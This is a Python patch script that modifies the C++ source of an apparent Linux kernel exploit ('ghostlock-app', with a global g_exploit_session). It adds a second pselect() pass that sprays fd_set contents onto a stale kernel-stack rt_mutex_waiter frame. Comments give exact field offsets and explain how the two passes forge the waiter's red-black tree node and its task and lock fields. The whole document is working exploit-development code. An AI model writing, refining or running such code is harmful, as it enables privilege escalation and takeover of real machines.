p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

# 1) allow a per-pass shift override
old1 = """    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {
        return session::g_exploit_session.profile.loaded()
                   ? context->layout.waiter_shift.value_or(0)
                   : kernel::PSELECT_WAITER_WORD_SHIFT;
    }"""
new1 = """    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {
        /* GLK_SHIFT overrides the tuned shift for one pass.  The window reaches
         * only words_per_set (5) waiter words per fd_set and the three sets are
         * separate kernel-stack buffers, so a single call can never cover the
         * whole struct rt_mutex_waiter: with the profile shift (4) only
         * waiter+0x20..0x40 is reachable, i.e. tree_entry (0x00..0x10) is left
         * untouched and rt_mutex_dequeue() sees RB_EMPTY_NODE() and returns.
         * Two passes (shift 8 for the tree node, shift 4 for task/lock) fill it. */
        if (const char *ov = std::getenv("GLK_SHIFT"); ov != nullptr) {
            return static_cast<int32_t>(std::atoi(ov));
        }
        return session::g_exploit_session.profile.loaded()
                   ? context->layout.waiter_shift.value_or(0)
                   : kernel::PSELECT_WAITER_WORD_SHIFT;
    }"""
assert old1 in s, "shift fn not found"
s = s.replace(old1, new1, 1)

# 2) second stamping pass inside the attempt
old2 = """            select_errno = errno;
            route::restore_standard_io(stdio_backup);
            pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d\\n","""
new2 = """            select_errno = errno;
            route::restore_standard_io(stdio_backup);
            if (std::getenv("GLK_TWO_PASS") != nullptr) {
                /* Second pass at shift 8: tree_entry.rb_parent_color(0x00),
                 * rb_right(0x08), rb_left(0x10) and pi_tree.rs_parent(0x18).
                 * Same call depth as the first pass, so the kernel-stack copy of
                 * the fd_sets lands on the same stale waiter frame. */
                (void) setenv("GLK_SHIFT", "8", 1);
                route::select_stack_build_fdsets(this);
                errno = 0;
                if (layout.compact_waiter.value_or(0)) {
                    uint32_t timeout_us2 = profile.select_timeout_us();
                    struct timespec ts2 = {
                        .tv_sec = timeout_us2 / 1000000,
                        .tv_nsec = (long) (timeout_us2 % 1000000) * 1000,
                    };
                    select_result = pselect(
                        PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                        exception_set.raw(), &ts2, nullptr);
                }
                route::restore_standard_io(stdio_backup);
                (void) unsetenv("GLK_SHIFT");
                pr_info("pselect pass2 shift=8 tree_pc=%016llx tree_right=%016llx "
                        "tree_left=%016llx ret=%d\\n",
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 0),
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 1),
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 2),
                        select_result);
            }
            pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d\\n","""
assert old2 in s, "post-select anchor not found"
s = s.replace(old2, new2, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("two-pass stamping added")
